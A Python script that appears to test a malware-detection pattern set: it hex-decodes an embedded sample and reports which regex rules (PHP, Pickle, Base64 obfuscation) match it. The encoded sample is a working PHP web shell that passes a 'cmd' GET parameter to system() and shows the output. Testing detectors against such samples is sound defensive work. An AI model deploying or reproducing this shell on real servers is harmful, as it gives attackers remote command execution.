
import re
import json
import binascii

hex_payload = "3c3f7068700a696628697373657428245f4745545b27636d64275d29297b0a202020206563686f20223c7072653e223b0a2020202024636d64203d2028245f4745545b27636d64275d293b0a2020202073797374656d2824636d64293b0a202020206563686f20223c2f7072653e223b0a2020202064696528293b0a7d0a3f3e0a0a3c21444f43545950452068746d6c3e0a3c68746d6c3e0a3c686561643e0a202020203c7469746c653e576562205368656c6c3c2f7469746c653e0a202020203c7374796c653e0a2020202020202020626f6479207b206261636b67726f756e642d636f6c6f723a20626c61636b3b20636f6c6f723a20233030666630303b20666f6e742d66616d696c793a206d6f6e6f73706163653b2070616464696e673a20323070783b207d0a2020202020202020696e7075745b747970653d746578745d207b2077696474683a203830253b206261636b67726f756e643a20233131313b20636f6c6f723a20233066303b20626f726465723a2031707820736f6c696420233066303b2070616464696e673a20313070783b207d0a2020202020202020696e7075745b747970653d7375626d69745d207b206261636b67726f756e643a20233066303b20636f6c6f723a20626c61636b3b2070616464696e673a20313070783b20626f726465723a206e6f6e653b207d0a202020203c2f7374796c653e0a3c2f686561643e0a3c626f64793e0a202020203c68313e4f6d277320576562205368656c6c20f09f92803c2f68313e0a202020203c666f726d206d6574686f643d22474554223e0a20202020202020203c696e70757420747970653d227465787422206e616d653d22636d642220706c616365686f6c6465723d22456e74657220636f6d6d616e64206c696b65206c73202d6c612c2077686f616d692c206574632e22206175746f666f6375733e0a20202020202020203c696e70757420747970653d227375626d6974222076616c75653d2252756e223e0a202020203c2f666f726d3e0a0a202020203c3f7068700a20202020696628697373657428245f4745545b27636d64275d29297b0a20202020202020206563686f20223c68333e4f75747075743a3c2f68333e3c7072653e223b0a202020202020202073797374656d28245f4745545b27636d64275d293b0a20202020202020206563686f20223c2f7072653e223b0a202020207d0a202020203f3e0a3c2f626f64793e0a3c2f68746d6c3e0a "


# Remove any whitespace/newlines from the pasted hex
hex_payload = "".join(hex_payload.split())

try:
    decoded = binascii.unhexlify(hex_payload).decode('utf-8', errors='ignore')
    print("Decoded content length:", len(decoded))
except Exception as e:
    print("Decoding failed:", e)
    exit(1)

with open("Patterns.json", "r") as f:
    patterns = json.load(f)


output = []
output.append(f"Decoded content length: {len(decoded)}")

output.append("\n--- Scanning Patterns ---")
for name, details in patterns.items():
    pattern = details["pattern"]
    try:
        if re.search(pattern, decoded, re.DOTALL | re.IGNORECASE):
            output.append(f"MATCH: {name}")
    except Exception as e:
        output.append(f"Error scanning {name}: {e}")

output.append("\n--- Scanning Hex String (Simulating 'Base64' check) ---")

# Check why Pickle matches.
pickle_pattern = patterns["Pickle"]["pattern"]
match = re.search(pickle_pattern, decoded, re.DOTALL | re.IGNORECASE)
if match:
    output.append(f"Pickle Matched on Decoded Text: '{match.group(0)}'")
else:
    output.append("Pickle DID NOT match Decoded Text")

# Check why Base64 matches
base64_pattern = patterns["Base64_Obfuscation"]["pattern"]
match = re.search(base64_pattern, hex_payload, re.DOTALL | re.IGNORECASE) 
if match:
    output.append(f"Base64 Matched on Hex Payload: '{match.group(0)}'")
else:
    match = re.search(base64_pattern, decoded, re.DOTALL | re.IGNORECASE) 
    if match:
        output.append(f"Base64 Matched on Decoded Payload: '{match.group(0)}'")
    else:
        output.append("Base64 DID NOT match")

# Check why PHP matches (or doesn't)
php_pattern = patterns["PHP"]["pattern"]
match = re.search(php_pattern, decoded, re.DOTALL | re.IGNORECASE)
if match:
    output.append(f"PHP Matched on Decoded Text: '{match.group(0)}'")
else:
    output.append("PHP DID NOT match Decoded Text")

with open("results.txt", "w", encoding="utf-8") as f:
    f.write("\n".join(output))

